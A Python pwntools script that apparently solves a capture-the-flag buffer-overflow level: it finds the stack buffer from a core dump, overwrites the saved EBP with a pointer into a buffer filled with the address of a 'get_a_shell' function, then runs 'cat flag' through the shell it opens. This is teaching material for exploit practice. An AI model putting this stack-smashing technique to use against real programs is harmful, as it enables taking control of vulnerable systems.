# SETUP BOILERPLATE
from pwn import *
import os

DEBUG = False # toggles gdb.debug or process
elf = ELF('./bof-level05') # replace this with the actual level

# crash the process to get a core file and find the buffer address (still boilerplate)

io = elf.process(env=os.environ, setuid=False)
io.sendline(cyclic(1000)) # send 1000 junk characters
io.wait()
core = io.corefile
buffer_address = core.stack.find(cyclic(50))
os.unlink(core.path) # delete the file now that we're done with it

# launch the main process (still boilerplate)
if DEBUG:
    context.log_level = 'DEBUG'
    context.terminal = ['tmux', 'splitw', '-h']
    io = elf.debug(env={})
else:
    io = elf.process(env=os.environ)
# exploit the program!


# First fill the buffer with the shell adress several times
# then overwrite the saved EBP with a pointer
# back into the buffer.
# so essentially the EBP is set to our fake address.
# and when the program reaches there, it lands right in the pool of shell addresses

addr_get_a_shell = p32(elf.symbols['get_a_shell'])

payload = addr_get_a_shell * 34
payload += p32(buffer_address)

io.send(payload)

# get the flag
# p.interactive()
sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
